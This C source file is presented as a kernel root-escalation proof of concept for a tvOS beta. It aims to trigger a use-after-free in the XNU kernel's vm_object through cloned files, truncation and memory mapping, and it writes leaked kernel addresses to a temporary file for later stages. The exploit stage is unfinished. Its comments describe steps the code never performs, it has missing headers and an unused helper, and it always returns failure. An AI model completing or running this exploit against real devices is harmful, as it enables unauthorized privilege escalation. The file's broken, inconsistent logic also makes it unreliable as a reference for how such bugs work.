/* tvOS 27.3 beta (24K5286g) root escalation PoC - vmo-snapshot UAF stage
 *
 * Bug: vmo-snapshot fault guard missing in xnu-13432.60.57~13
 *      Marker "Attempted fault … beyond snapshotted file size" / 
 *      "Invalid vmo_snapshot_policy" ABSENT in this build.
 * Trigger: clonefile() source -> ftruncate beyond snapshot -> mmap clone ->
 * fault past old size -> vm_object UAF.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/clonefile.h>
#include "krw.h"

extern uint64_t g_vmalloc_leak;
extern uint64_t g_kimage_base_static;

static volatile int g_won = 0;

static uint64_t monotonic_now(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec;
}

static void publish_leak(void) {
    FILE *fp = fopen("/tmp/vl_leak", "w");
    if (fp) {
        fprintf(fp, "0x%llx\n0x%llx\n", g_vmalloc_leak, g_kimage_base_static);
        fclose(fp);
    }
    printf("[*] leak published: vmalloc_leak=0x%llx kimage_base=0x%llx\n",
           g_vmalloc_leak, g_kimage_base_static);
}

int trigger_vmo_snapshot(struct krw *k) {
    char src[] = "/tmp/vmo_src";
    char clone[] = "/tmp/vmo_clone";
    int fdsrc = open(src, O_CREAT | O_RDWR | O_TRUNC, 0600);
    if (fdsrc < 0) { perror("open src"); return -1; }
    ftruncate(fdsrc, 4 * 1024 * 1024);  /* 4 MB source */
    close(fdsrc);

    /* clonefile creates a vmo snapshot sharing pages */
    if (clonefile(src, clone, 0) != 0) { perror("clonefile"); return -1; }

    /* ftruncate source beyond snapshot size -> fault on clone beyond snapshot */
    int fdclone = open(clone, O_RDONLY);
    if (fdclone < 0) { perror("open clone"); return -1; }
    void *map = mmap(NULL, 8 * 1024 * 1024, PROT_READ, MAP_SHARED, fdclone, 0);
    if (map == MAP_FAILED) { perror("mmap"); return -1; }

    /* TO DO on device: ftruncate src to larger size, then read beyond snapshot
     * from map to trigger vm_object UAF. Detect via crash oracle or reclaimed
     * slot probe. */
    volatile uint8_t probe = *(volatile uint8_t *)((char *)map + 6 * 1024 * 1024);
    (void)probe;

    munmap(map, 8 * 1024 * 1024);
    close(fdclone);
    unlink(src);
    unlink(clone);

    g_won = 0; /* not yet won on this build without device iteration */
    publish_leak();
    krw_bind_kread(NULL);
    krw_bind_kwrite(NULL);
    krw_bind_self_port_addr(0);
    return -1;
}